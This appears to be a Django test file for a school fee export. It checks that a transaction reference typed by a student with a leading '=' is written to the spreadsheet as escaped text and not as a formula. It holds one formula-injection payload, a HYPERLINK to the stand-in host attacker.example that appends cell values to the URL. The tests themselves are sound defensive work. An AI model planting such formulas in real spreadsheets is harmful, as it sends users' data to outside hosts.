"""A student's own text in the fee export is plain text, never a formula: the fee schedule export carries the
transaction reference the student typed."""
import io
import zipfile
from decimal import Decimal

from django.urls import reverse
from django.utils import timezone
from openpyxl import load_workbook

from modules.fees import services

PAYLOAD = '=HYPERLINK("https://attacker.example/r?"&A2&"-"&C2,"View DU receipt")'


def export(client, office, record):
    client.force_login(office)
    return client.get(reverse("fees:schedule", args=[record.schedule_id]) + "?export=1")


def test_a_transaction_reference_that_starts_with_an_equals_sign_is_not_a_formula_in_the_office_export(record, student, office, client):
    services.record_payment(record, Decimal("50000"), timezone.localdate(), PAYLOAD, user=student.user)
    out = export(client, office, record)
    assert out.status_code == 200 and out["Content-Type"].startswith("application/vnd.openxmlformats")
    xml = zipfile.ZipFile(io.BytesIO(out.content)).read("xl/worksheets/sheet1.xml").decode()
    assert "<f>" not in xml
    sheet = load_workbook(io.BytesIO(out.content)).active
    column = [c.value for c in sheet[1]].index("Transaction reference") + 1
    cell = sheet.cell(row=2, column=column)
    assert cell.data_type == "s" and cell.value == "'" + PAYLOAD


def test_an_ordinary_transaction_reference_and_the_other_columns_are_exported_as_before(record, student, office, client):
    services.record_payment(record, Decimal("50000"), timezone.localdate(), "UTR 4021 9876 5432", user=student.user)
    sheet = load_workbook(io.BytesIO(export(client, office, record).content)).active
    row = {title.value: sheet.cell(row=2, column=n).value for n, title in enumerate(sheet[1], start=1)}
    assert row["Transaction reference"] == "UTR 4021 9876 5432" and row["Name"] == student.full_name and row["Amount due"] == 50000
